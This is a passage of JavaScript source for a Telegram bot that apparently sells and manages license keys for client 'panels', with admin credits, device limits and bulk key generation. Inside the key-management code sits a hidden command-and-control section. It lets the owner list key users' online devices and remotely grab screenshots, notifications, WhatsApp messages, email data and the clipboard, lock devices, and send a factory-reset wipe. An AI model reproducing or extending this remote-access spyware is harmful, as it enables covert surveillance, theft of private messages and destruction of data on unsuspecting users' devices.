      return bot.editMessageText(payload.text, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: payload.buttons } });
    }

    else if (data.startsWith('admtoggle:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split(':');
      const targetId = parseInt(parts[1], 10);
      const panel = sanitizePanelCode(parts[2]);
      if (!isValidPanel(panel)) return bot.answerCallbackQuery(query.id, { text: 'Invalid panel', show_alert: true });

      const adm = await AdminModel.findOne({ userId: targetId });
      if (!adm) return bot.answerCallbackQuery(query.id, { text: 'Admin not found', show_alert: true });

      let panels = (adm.panels || []).map(p => sanitizePanelCode(p)).filter(p => p && p !== 'ALL');
      if (panels.includes(panel)) panels = panels.filter(p => p !== panel);
      else panels.push(panel);
      adm.panels = panels;
      await adm.save();

      await bot.answerCallbackQuery(query.id, { text: `${panel} ${panels.includes(panel) ? 'added' : 'removed'}` });
      const payload = await renderAdminReviewPayload(targetId);
      return bot.editMessageText(payload.text, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: payload.buttons } });
    }

    else if (data.startsWith('adm_addcredits:') || data.startsWith('adm_subcredits:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const isAdd = data.startsWith('adm_addcredits:');
      const targetId = parseInt(data.split(':')[1], 10);
      await bot.answerCallbackQuery(query.id, { text: 'Credits amount type karo' });
      pendingAdminCredits.set(uid, { adminId: targetId, op: isAdd ? 'add' : 'sub', replyChatId: chatId });
      return bot.sendMessage(chatId, `💳 <b>${isAdd ? 'Add' : 'Remove'} Credits</b> for <code>${targetId}</code>\n\nAmount type karo:`, {
        parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `admview:${targetId}` }]] }
      });
    }

    else if (data.startsWith('adm_keys:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('adm_keys:'.length), 10);
      const keys = await KeyModel.find({ createdBy: targetId }).sort({ createdAt: -1 }).limit(20);
      if (!keys.length) return bot.answerCallbackQuery(query.id, { text: 'No keys', show_alert: true });
      let text = `<b>📋 Recent Keys by <code>${targetId}</code></b>\n\n`;
      keys.forEach((k, i) => {
        const st = buildKeyStatus(k);
        const s = st.isPaused ? '⏸' : (st.expired ? '❌' : '✅');
        text += `${i + 1}. ${s} <code>${k.key}</code>\n   [${k.panel}] ${k.durationLabel || '?'} | ${deviceLimitLabel(k.deviceLimit)}\n`;
      });
      return bot.editMessageText(text, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '⬅️ Back', callback_data: `admview:${targetId}` }]] } });
    }

    else if (data.startsWith('adm_remove:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('adm_remove:'.length), 10);
      await AdminModel.findOneAndDelete({ userId: targetId });
      await bot.answerCallbackQuery(query.id, { text: 'Admin removed', show_alert: true });
      return bot.editMessageText(`✅ Admin <code>${targetId}</code> removed.`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '⬅️ Back to Admins', callback_data: 'menu_admins' }]] }
      });
    }

    else if (data === 'adm_add_start') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      await bot.answerCallbackQuery(query.id, { text: 'User ID type karo' });
      pendingAdminAdd.set(uid, { step: 'id', replyChatId: chatId });
      return bot.sendMessage(chatId, `<b>➕ Add New Admin</b>\n\nUser ID type karo (numeric):`, {
        parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'menu_admins' }]] }
      });
    }

    // ===== GENERATE KEY - DYNAMIC PANEL SELECT =====
    else if (data === 'menu_gen_panel') {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const allPanels = getAllPanelsList();
      let panels = [];
      if (isOwner) {
        panels = allPanels.map(p => p.code);
      } else {
        const adminData = await AdminModel.findOne({ userId: uid });
        panels = allPanels.filter(p => adminHasPanel(adminData, p.code)).map(p => p.code);
        if (!panels.length) return bot.answerCallbackQuery(query.id, { text: 'No panel access. Contact owner.', show_alert: true });
      }
      const panelButtons = panels.map(code => {
        const icon = code === 'DEFAULT' ? '🆓' : (code === 'PAID_V2' ? '💎' : (code === 'NOCTURN' ? '🌙' : '🧩'));
        return [{ text: `${icon} ${code}`, callback_data: `genpanel:${code}` }];
      });
      panelButtons.push([{ text: '⬅️ Back', callback_data: 'menu_main' }]);
      return bot.editMessageText(`<b>🔑 GENERATE KEY</b>\n\nPanel select karo:`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: panelButtons }
      });
    }

    else if (data.startsWith('genpanel:')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const selectedPanel = sanitizePanelCode(data.slice('genpanel:'.length));
      if (!isValidPanel(selectedPanel)) return bot.answerCallbackQuery(query.id, { text: 'Invalid panel', show_alert: true });
      if (!isOwner) {
        const adminData = await AdminModel.findOne({ userId: uid });
        if (!adminHasPanel(adminData, selectedPanel)) return bot.answerCallbackQuery(query.id, { text: `No ${selectedPanel} access`, show_alert: true });
      }
      return bot.editMessageText(
        `<b>🔑 ${selectedPanel}</b>\n\nDuration select karo:`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [
            [{ text: '1 Day', callback_data: `gendur:${selectedPanel}:1d` }, { text: '3 Days', callback_data: `gendur:${selectedPanel}:3d` }],
            [{ text: '7 Days', callback_data: `gendur:${selectedPanel}:7d` }, { text: '15 Days', callback_data: `gendur:${selectedPanel}:15d` }],
            [{ text: '30 Days', callback_data: `gendur:${selectedPanel}:30d` }, { text: '60 Days', callback_data: `gendur:${selectedPanel}:60d` }],
            [{ text: '✏️ Custom Duration', callback_data: `gendur:${selectedPanel}:custom` }],
            [{ text: '⬅️ Back', callback_data: 'menu_gen_panel' }]
          ] }
        }
      );
    }

    else if (data.startsWith('gendur:') && data.endsWith(':custom')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const selectedPanel = sanitizePanelCode(data.split(':')[1]);
      await bot.answerCallbackQuery(query.id, { text: 'Duration type karo' });
      pendingCustomDuration.set(uid, { panel: selectedPanel, replyChatId: chatId });
      return bot.editMessageText(
        `✏️ <b>${selectedPanel}</b>\n\nDuration type karo chat mein (e.g. <code>12h</code>, <code>7d</code>, <code>30</code>):`,
        { chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `genpanel:${selectedPanel}` }]] } }
      );
    }

    else if (data.startsWith('gendur:')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const parts = data.split(':');
      const selectedPanel = sanitizePanelCode(parts[1]);
      const parsed = parseDuration(parts[2]);
      if (!parsed) return bot.answerCallbackQuery(query.id, { text: 'Invalid duration', show_alert: true });

      const durationLabel = formatDurationLabel(parsed);
      const durationMs = parsed.ms;

      if (!isOwner) {
        const adminData = await AdminModel.findOne({ userId: uid });
        const reqCredits = calculateCredits(durationMs);
        if (!adminData || adminData.credits < reqCredits) return bot.answerCallbackQuery(query.id, { text: `Need ${reqCredits} credits`, show_alert: true });
        if (!adminHasPanel(adminData, selectedPanel)) return bot.answerCallbackQuery(query.id, { text: `No ${selectedPanel} access`, show_alert: true });
      }

      if (isOwner) {
        const reqId = `${uid}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
        pendingGenDevice.set(reqId, { userId: uid, replyChatId: chatId, durationMs, durationLabel, panel: selectedPanel, customKey: null });
        await bot.answerCallbackQuery(query.id, { text: 'Device limit choose karo' });
        await bot.deleteMessage(chatId, msgId).catch(() => {});
        return askOwnerDeviceLimit(chatId, reqId, durationLabel, null, selectedPanel);
      } else {
        await bot.answerCallbackQuery(query.id, { text: 'Generating...' });
        await bot.deleteMessage(chatId, msgId).catch(() => {});
        return issueSingleKeyWithCredits({ clickerId: uid, replyChatId: chatId, durationMs, durationLabel, panel: selectedPanel, customKey: null, requestedDeviceLimit: '1', query: null });
      }
    }

    else if (data.startsWith('gendev:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split(':');
      const requestedDeviceLimit = parts[1] === 'unlimited' ? 'unlimited' : parts[1];
      const reqId = parts.slice(2).join(':');
      const pending = pendingGenDevice.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expire.' });
      pendingGenDevice.delete(reqId);
      await bot.answerCallbackQuery(query.id, { text: 'Generating...' });
      await bot.deleteMessage(chatId, msgId).catch(() => {});
      await issueSingleKeyWithCredits({ clickerId: uid, replyChatId: chatId, durationMs: pending.durationMs, durationLabel: pending.durationLabel, panel: pending.panel, customKey: pending.customKey || null, requestedDeviceLimit, query: null });
    }

    else if (data.startsWith('gencustom:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const reqId = data.slice('gencustom:'.length);
      const pending = pendingGenDevice.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expire.' });
      await bot.answerCallbackQuery(query.id, { text: 'Custom number type karo' });
      pendingCustomLimit.set(reqId, { userId: uid, replyChatId: chatId, durationMs: pending.durationMs, durationLabel: pending.durationLabel, panel: pending.panel, customKey: pending.customKey || null });
      pendingGenDevice.delete(reqId);
      return bot.sendMessage(chatId, '✏️ Device limit number type karo (1-10000):');
    }

    else if (data.startsWith('gencancel:')) {
      const reqId = data.slice('gencancel:'.length);
      pendingGenDevice.delete(reqId);
      pendingCustomLimit.delete(reqId);
      await bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
      return bot.editMessageText('Key generation cancelled.', { chat_id: chatId, message_id: msgId });
    }

    // ===== DEVICES (OWNER) =====
    else if (data === 'menu_devices') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const buttons = [];
      for (let [id, d] of activeDevices) {
        if (Date.now() - d.lastSeen < DEVICE_TIMEOUT_MS) buttons.push([{ text: `${d.brand} ${d.model} (${id.substr(0,6)})`, callback_data: `dev_${id}` }]);
      }
      buttons.push([{ text: '⬅️ Back', callback_data: 'menu_main' }]);
      return bot.editMessageText(buttons.length === 1 ? 'No devices online.' : 'Select an online device:', { chat_id: chatId, message_id: msgId, reply_markup: { inline_keyboard: buttons } });
    }
    else if (data.startsWith('dev_')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const deviceId = data.slice(4);
      return bot.editMessageText(`<b>Device Controls:</b> <code>${deviceId}</code>`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [
          [{ text: 'Screenshot', callback_data: `cmd_screenshot_${deviceId}` }, { text: 'Read Notifs', callback_data: `cmd_notif_${deviceId}` }],
          [{ text: 'WhatsApp (5)', callback_data: `cmd_whatsapp_${deviceId}` }, { text: 'Emails', callback_data: `cmd_gmaildb_${deviceId}` }],
          [{ text: 'Clipboard', callback_data: `cmd_clipboard_${deviceId}` }, { text: 'Lock Device', callback_data: `cmd_lock_${deviceId}` }],
          [{ text: '⬅️ Back to Devices', callback_data: 'menu_devices' }]
        ] }
      });
    }
    else if (data.startsWith('cmd_')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split('_');
      const action = parts[1];
      const deviceId = parts.slice(2).join('_');
      bot.answerCallbackQuery(query.id, { text: `Running ${action}...` });
      try {
        if (action === 'lock') return bot.sendMessage(chatId, `Enter unlock key using /lock <id> <key>`);
        const resObj = await c2RunCommand(deviceId, action, 60000);
        const res = resObj.output || '';
        if (action === 'screenshot') {
          if (res === 'ERROR') throw new Error('Screen capture failed');
          await bot.sendPhoto(chatId, Buffer.from(res, 'base64'), { caption: `Screen from ${deviceId}` });
        } else {
          bot.sendMessage(chatId, `<pre>${escapeHTML(res || '(empty)')}</pre>`, { parse_mode: 'HTML' });
        }
      } catch (e) { bot.sendMessage(chatId, `Error: ${escapeHTML(e.message)}`); }
    }

    // ===== COMMANDS HELP =====
    else if (data === 'menu_keys') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      return bot.editMessageText(
        `<b>📋 COMMANDS</b>\n\n` +
        `/addpanel &lt;CODE&gt; [PREFIX] [exempt|strict]\n` +
        `/delpanel &lt;CODE&gt;\n` +
        `/panels\n` +
        `/findkey &lt;text&gt;, /checkkey &lt;KEY&gt;, /delkey &lt;KEY&gt;\n` +
        `/reset &lt;KEY&gt;, /mykeys, /mycredits, /bulk\n` +
        `/setversion, /regcodehash, /blacklist, /unblacklist, /killsessions`,
        { chat_id: chatId, message_id: msgId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '⬅️ Back', callback_data: 'menu_main' }]] } }
      );
    }

    // ===== C2 & BULK (Dynamic Panels) =====
    if (data.startsWith("c2cancel:")) return bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
    if (data.startsWith("c2reset:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
      const deviceId = data.slice('c2reset:'.length);
      try {
        await c2RunCommand(deviceId, '__factory_reset__', 30000);
        bot.sendMessage(query.from.id, `Wipe dispatched to ${deviceId}`);
      } catch (e) { bot.sendMessage(query.from.id, `${escapeHTML(e.message)}`); }
    }

    if (data.startsWith("bulkdev:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: "Sirf Owner.", show_alert: true });
      const parts = data.split(":");
      const deviceLimit = parts[1] === 'unlimited' ? 'unlimited' : '1';
      const reqId = parts.slice(2).join(":");
      const pending = pendingBulkKey.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: "Expired." });
      const rows = [];
      const panels = getAllPanelsList();
      for (let i = 0; i < panels.length; i += 2) {
        const chunk = panels.slice(i, i + 2).map(p => ({ text: p.code, callback_data: `bulkpanel:${p.code}:${reqId}:${deviceLimit}` }));
        rows.push(chunk);
      }
      await bot.sendMessage(pending.replyChatId, `Panel select karo (${deviceLimit === 'unlimited' ? 'Unlimited' : '1'}):`, { reply_markup: { inline_keyboard: rows } });
    }
    if (data.startsWith("bulkpanel:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: "Sirf Owner.", show_alert: true });
      const parts = data.split(":");
      const selectedPanel = isValidPanel(parts[1]) ? sanitizePanelCode(parts[1]) : 'DEFAULT';
      const deviceLimit = parts[3] === 'unlimited' ? 'unlimited' : '1';
      const reqId = parts[2];
      const pending = pendingBulkKey.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: "Expired." });
      pendingBulkKey.delete(reqId);
      await runBulkGeneration(query, pending, selectedPanel, deviceLimit);
    }
  } catch (err) {
    console.error("Callback error:", err);
  }
});

// ============================================================
// PANEL MANAGEMENT COMMANDS (OWNER)
// ============================================================
bot.onText(/\/addpanel\s+(\S+)(?:\s+(\S+))?(?:\s+(exempt|strict))?/i, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return bot.sendMessage(msg.chat.id, 'Sirf Owner!');
  const code = sanitizePanelCode(match[1]);
  if (!code || code.length < 2) return bot.sendMessage(msg.chat.id, 'Invalid panel code.');
  const prefix = sanitizePrefix(match[2], code);
  const exemptUpdate = (match[3] || '').toLowerCase() === 'exempt';

  await PanelModel.findOneAndUpdate(
    { code },
    { $set: { code, label: code.replace(/_/g, ' '), prefix, exemptUpdate, createdBy: MAIN_OWNER_ID } },
    { upsert: true, new: true }
  );
  await syncPanelsCache();
  bot.sendMessage(msg.chat.id, `✅ Panel saved: <code>${code}</code>\nPrefix: <code>${prefix}-XXXX-XXXX-XXXX</code>\nUpdate Exempt: <b>${exemptUpdate ? 'YES' : 'NO'}</b>`, { parse_mode: 'HTML' });
});

bot.onText(/\/delpanel\s+(\S+)/i, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return bot.sendMessage(msg.chat.id, 'Sirf Owner!');
  const code = sanitizePanelCode(match[1]);
  if (CORE_PANEL_CODES.has(code)) return bot.sendMessage(msg.chat.id, 'Core panels delete nahi ho sakte.');
  const res = await PanelModel.deleteOne({ code });
  await AdminModel.updateMany({}, { $pull: { panels: code } });
  await syncPanelsCache();
  bot.sendMessage(msg.chat.id, res.deletedCount ? `Deleted ${code}` : 'Panel not found.');
});

bot.onText(/\/panels/, async (msg) => {
  if (!(await isAdmin(msg.from.id))) return;
  const list = getAllPanelsList().map(p => `• <code>${p.code}</code> (${p.prefix}-...) — ${p.exemptUpdate ? 'Exempt' : 'Strict'}`);
  bot.sendMessage(msg.chat.id, `<b>Panels:</b>\n${list.join('\n')}`, { parse_mode: 'HTML' });
});

// ============================================================
// START, SECURITY & LEGACY COMMANDS
// ============================================================
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Access Denied!");
  let helpText = "🍪 <b>BISKUT KEY GENERATOR</b>\n\n/menu → Generate Key, Manage Panels, Admin Monitor\n/findkey, /checkkey, /delkey, /reset, /mykeys, /mycredits\n";
  if (chatId === MAIN_OWNER_ID) {
    helpText += "\n👑 <b>OWNER:</b>\n/addpanel, /delpanel, /panels\n/setversion, /regcodehash, /blacklist, /unblacklist, /killsessions\n/maintenance, /bulk, /systemstats, /allkeys, /broadcast\n";
  }
  bot.sendMessage(chatId, helpText, { parse_mode: 'HTML' });
});

bot.onText(/\/setversion(?: (.+))?/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const v = match[1]?.trim();
  if (!v) return bot.sendMessage(msg.from.id, 'Usage: /setversion 1.0.2');
  MIN_CLIENT_VERSION = v;
  bot.sendMessage(msg.from.id, `MIN_CLIENT_VERSION = ${v}`);
});

bot.onText(/\/regcodehash (.+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const parts = match[1].trim().split(/\s+/);
  if (parts.length < 2) return bot.sendMessage(msg.from.id, 'Usage: /regcodehash <ver> <hash>');
  const [version, codeHash] = parts;
  await CodeHashModel.updateMany({}, { $set: { active: false } });
  await CodeHashModel.findOneAndUpdate({ version }, { version, codeHash, offsetsHash: currentOffsetsHash(), active: true }, { upsert: true, new: true });
  bot.sendMessage(msg.from.id, `Registered codeHash for ${version}`);
});

bot.onText(/\/blacklist (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  await blacklistKeyAndHwid(match[1].trim().toUpperCase(), null, 'manual');
  bot.sendMessage(msg.from.id, `Blacklisted ${match[1]}`);
});

bot.onText(/\/unblacklist (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  await BlacklistModel.deleteMany({ $or: [{ key: match[1].trim().toUpperCase() }, { hwid: match[1].trim() }] });
  bot.sendMessage(msg.from.id, `Unblacklisted ${match[1]}`);
});

bot.onText(/\/killsessions(?:\s+(\S+))?/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  if (match[1]) {
    await SessionModel.updateMany({ key: match[1].trim().toUpperCase() }, { $set: { revoked: true } });
    bot.sendMessage(msg.from.id, `Killed ${match[1]}`);
  } else {
    await SessionModel.updateMany({}, { $set: { revoked: true } });
    bot.sendMessage(msg.from.id, 'Killed ALL');
  }
});

// ============================================================
// CUSTOM TEXT INPUTS (Panel Create + Admin Add + Credits + Limits)
// ============================================================
bot.on('message', async (msg) => {
  if (!msg.text || msg.text.startsWith('/')) return;
  const chatId = msg.from.id;
  const text = msg.text.trim();
  const isOwner = (chatId === MAIN_OWNER_ID);

  if (isOwner && pendingPanelCreate.has(chatId)) {
    pendingPanelCreate.delete(chatId);
    const parts = text.split(/\s+/);
    const code = sanitizePanelCode(parts[0]);
    if (!code || code.length < 2) return bot.sendMessage(chatId, 'Invalid panel code.');
    const prefix = sanitizePrefix(parts[1], code);
    const exemptUpdate = (parts[2] || '').toLowerCase() === 'exempt';
    await PanelModel.findOneAndUpdate(
      { code },
      { $set: { code, label: code.replace(/_/g, ' '), prefix, exemptUpdate, createdBy: MAIN_OWNER_ID } },
      { upsert: true, new: true }
    );
    await syncPanelsCache();
    return bot.sendMessage(chatId, `✅ Panel created: <code>${code}</code> (${prefix}-...)`, {
      parse_mode: 'HTML', reply_markup: renderPanelsMenuKeyboard()
    });
  }

  if (/^\d+$/.test(text)) {
    if (isOwner && pendingAdminAdd.has(chatId)) {
      const st = pendingAdminAdd.get(chatId);
      if (st.step === 'id') {
        const targetId = parseInt(text, 10);
        if (await AdminModel.findOne({ userId: targetId })) {
          pendingAdminAdd.delete(chatId);
          return bot.sendMessage(chatId, `⚠️ <code>${targetId}</code> is already an admin.`, { parse_mode: 'HTML' });
        }
        st.step = 'credits';
        st.targetId = targetId;
        pendingAdminAdd.set(chatId, st);
        return bot.sendMessage(chatId, `💳 Initial credits type karo for <code>${targetId}</code>:`, { parse_mode: 'HTML' });
      }
      if (st.step === 'credits') {
        const credits = parseInt(text, 10) || 0;
        const targetId = st.targetId;
        pendingAdminAdd.delete(chatId);
        await AdminModel.create({ userId: targetId, credits, panels: ['DEFAULT'] });
        return bot.sendMessage(chatId, `✅ Admin Added: <code>${targetId}</code> (${credits} credits)`, {
          parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '👤 Review Admin', callback_data: `admview:${targetId}` }]] }
        });
      }
    }

    if (isOwner && pendingAdminCredits.has(chatId)) {
      const st = pendingAdminCredits.get(chatId);
      pendingAdminCredits.delete(chatId);
      const amount = parseInt(text, 10);
      const adm = await AdminModel.findOne({ userId: st.adminId });
      if (!adm) return bot.sendMessage(chatId, 'Admin not found.');
      adm.credits = st.op === 'add' ? adm.credits + amount : Math.max(0, adm.credits - amount);
      await adm.save();
      return bot.sendMessage(chatId, `✅ <code>${st.adminId}</code> → <b>${adm.credits}</b> credits`, { parse_mode: 'HTML' });
    }

    for (const [k, v] of pendingCustomLimit) {
      if (v.userId === chatId) {
        pendingCustomLimit.delete(k);
        const n = parseInt(text, 10);
        if (!n || n < 1 || n > 10000) return bot.sendMessage(chatId, "1-10000 ke beech number likho.");
        return issueSingleKeyWithCredits({ clickerId: chatId, replyChatId: v.replyChatId, durationMs: v.durationMs, durationLabel: v.durationLabel, panel: v.panel, customKey: v.customKey, requestedDeviceLimit: String(n), query: null });
      }
    }
  }

  const durPending = pendingCustomDuration.get(chatId);
  if (durPending && (/^\d+$/.test(text) || /^\d+(?:\.\d+)?\s*[smhdw]$/i.test(text))) {
    pendingCustomDuration.delete(chatId);
    const parsed = parseDuration(text);
    if (!parsed) return bot.sendMessage(chatId, 'Invalid duration.');
    const durationLabel = formatDurationLabel(parsed);
    if (!isOwner) {
      return issueSingleKeyWithCredits({ clickerId: chatId, replyChatId: chatId, durationMs: parsed.ms, durationLabel, panel: durPending.panel, customKey: null, requestedDeviceLimit: '1', query: null });
    }
    const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
    pendingGenDevice.set(reqId, { userId: chatId, replyChatId: chatId, durationMs: parsed.ms, durationLabel, panel: durPending.panel, customKey: null });
    return askOwnerDeviceLimit(chatId, reqId, durationLabel, null, durPending.panel);
  }
});

// ============================================================
// KEY GENERATION CORE & BULK
// ============================================================
async function issueSingleKeyWithCredits({ clickerId, replyChatId, durationMs, durationLabel, panel, customKey, requestedDeviceLimit, query }) {
  const isOwner = (clickerId === MAIN_OWNER_ID);
  const deviceLimit = parseDeviceLimit(requestedDeviceLimit, isOwner);
  const reqCredits = calculateCredits(durationMs);
  const normalizedPanel = sanitizePanelCode(panel) || 'DEFAULT';

  if (!isOwner) {
    const adminData = await AdminModel.findOne({ userId: clickerId });
    if (!adminData || adminData.credits < reqCredits) {
      if (query) await bot.answerCallbackQuery(query.id, { text: "Insufficient credits!" });
      return bot.sendMessage(replyChatId, `Need ${reqCredits} credits.`);
    }
    if (!adminHasPanel(adminData, normalizedPanel)) {
      if (query) await bot.answerCallbackQuery(query.id, { text: `No ${normalizedPanel} panel access`, show_alert: true });
      return bot.sendMessage(replyChatId, `No access to ${normalizedPanel}.`);
    }
    adminData.credits -= reqCredits;
    adminData.lastActiveAt = serverNow();
    await adminData.save();
  }
  try {
    const created = await createKeyInDb({ durationMs, durationLabel, panel: normalizedPanel, createdBy: clickerId, customKey: customKey || null, deviceLimit });
    if (query) await bot.answerCallbackQuery(query.id, { text: "Key generated!" });
    let outText = `<b>🔑 ${normalizedPanel} Key Generated!</b>\n\nPanel: <b>${normalizedPanel}</b>\nDevice: <b>${deviceLimitLabel(deviceLimit)}</b>\nValidity: <b>${durationLabel}</b>\nExpires: <code>${new Date(created.expiry).toISOString()}</code>\n\n<code>${created.key}</code>`;
    if (!isOwner) {
      const ua = await AdminModel.findOne({ userId: clickerId });
      outText += `\n\nCredits Left: <b>${ua ? ua.credits : 0}</b>`;
    }
    await bot.sendMessage(replyChatId, outText, { parse_mode: 'HTML' });
  } catch (err) {
    if (!isOwner) await AdminModel.findOneAndUpdate({ userId: clickerId }, { $inc: { credits: reqCredits } });
    await bot.sendMessage(replyChatId, `${err.message}`);
  }
}

bot.onText(/\/bulk(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Main Owner!");
  const input = match[1] ? match[1].trim().split(/\s+/) : [];
  const count = parseInt(input[0]);
  if (!count || count < 1 || count > 10000) return bot.sendMessage(chatId, "Usage: /bulk [count] [duration]");
  const parsed = parseDuration(input[1] || '30');
  if (!parsed) return bot.sendMessage(chatId, "Invalid duration.");
  const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
  pendingBulkKey.set(reqId, { userId: chatId, replyChatId: msg.chat.id, count, durationMs: parsed.ms, durationLabel: formatDurationLabel(parsed) });
  await bot.sendMessage(msg.chat.id, `Bulk Keys - ${count}x ${formatDurationLabel(parsed)}\n\nDevice type:`, {
    reply_markup: { inline_keyboard: [[{ text: '1 Device', callback_data: `bulkdev:1:${reqId}` }, { text: 'Unlimited', callback_data: `bulkdev:unlimited:${reqId}` }]] }
  });
});

async function runBulkGeneration(query, pending, selectedPanel, deviceLimit) {
  const safeDeviceLimit = parseDeviceLimit(deviceLimit, true);
  const { userId, replyChatId, count, durationMs, durationLabel } = pending;
  const createdAt = serverNow();
  const expiryTime = createdAt + durationMs;
  const keysBatch = [];
  const generatedKeys = [];
  const usedSet = new Set();
  while (generatedKeys.length < count) {
    const newKey = generateKeyForPanel(selectedPanel);
    if (!usedSet.has(newKey)) {
      usedSet.add(newKey);
      generatedKeys.push(newKey);
      keysBatch.push({ key: newKey, panel: selectedPanel, expiry: expiryTime, createdAt, durationMs, durationLabel, createdBy: userId, hwid: null, hwids: [], isPaused: false, pausedRemainingTime: 0, deviceLimit: safeDeviceLimit });
    }
  }
  for (let i = 0; i < keysBatch.length; i += 1000) await KeyModel.insertMany(keysBatch.slice(i, i + 1000), { ordered: false });
  await bot.sendDocument(replyChatId, Buffer.from(generatedKeys.join('\n'), 'utf-8'), { caption: `${count} ${selectedPanel} Keys (${durationLabel})` }, { filename: `bulk_${selectedPanel.toLowerCase()}_${count}.txt`, contentType: 'text/plain' });
  await bot.answerCallbackQuery(query.id, { text: `${count} keys ready!` }).catch(() => {});
}

// ============================================================
// ADMIN & OWNER UTILS
// ============================================================
bot.onText(/\/setpanels (\d+)\s+(.+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const targetId = parseInt(match[1], 10);
  const parts = match[2].trim().toUpperCase().split(/[\s,]+/).filter(Boolean);
  const panels = parts.includes('ALL') ? ['ALL'] : parts.map(sanitizePanelCode).filter(isValidPanel);
  if (!panels.length) return bot.sendMessage(msg.chat.id, "Valid panel nahi mila.");
  const updated = await AdminModel.findOneAndUpdate({ userId: targetId }, { $set: { panels } }, { new: true });
  bot.sendMessage(msg.chat.id, updated ? `Panels for ${targetId}: ${panels.join(', ')}` : 'Admin not found.');
});

bot.onText(/\/findkey(?: (.+))?/, async (msg, match) => {
  if (!(await isAdmin(msg.from.id))) return;
  const q = (match[1] || '').trim();
  if (!q) return bot.sendMessage(msg.chat.id, "Usage: /findkey M1-XXXX");
  const keys = await KeyModel.find({ key: new RegExp(q.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i') }).sort({ createdAt: -1 }).limit(30);
  if (!keys.length) return bot.sendMessage(msg.chat.id, `No keys: ${q}`);
  bot.sendMessage(msg.chat.id, keys.map(k => `${k.key} [${k.panel}] ${k.durationLabel || '?'}`).join('\n'));
});

bot.onText(/\/checkkey(?: (.+))?/, async (msg, match) => {
  if (!(await isAdmin(msg.from.id))) return;
  const target = (match[1] || '').trim().toUpperCase();
  const k = await KeyModel.findOne({ key: target });
  if (!k) return bot.sendMessage(msg.chat.id, `Not found: ${target}`);
  const st = buildKeyStatus(k);
  bot.sendMessage(msg.chat.id, `<code>${k.key}</code>\nPanel: ${k.panel}\nStatus: ${st.isPaused ? 'PAUSED' : (st.expired ? 'EXPIRED' : 'ACTIVE')}\nLimit: ${deviceLimitLabel(k.deviceLimit)}\nRemaining: ${st.remainingText}`, { parse_mode: 'HTML' });
});

bot.onText(/\/delkey(?: (.+))?/, async (msg, match) => {
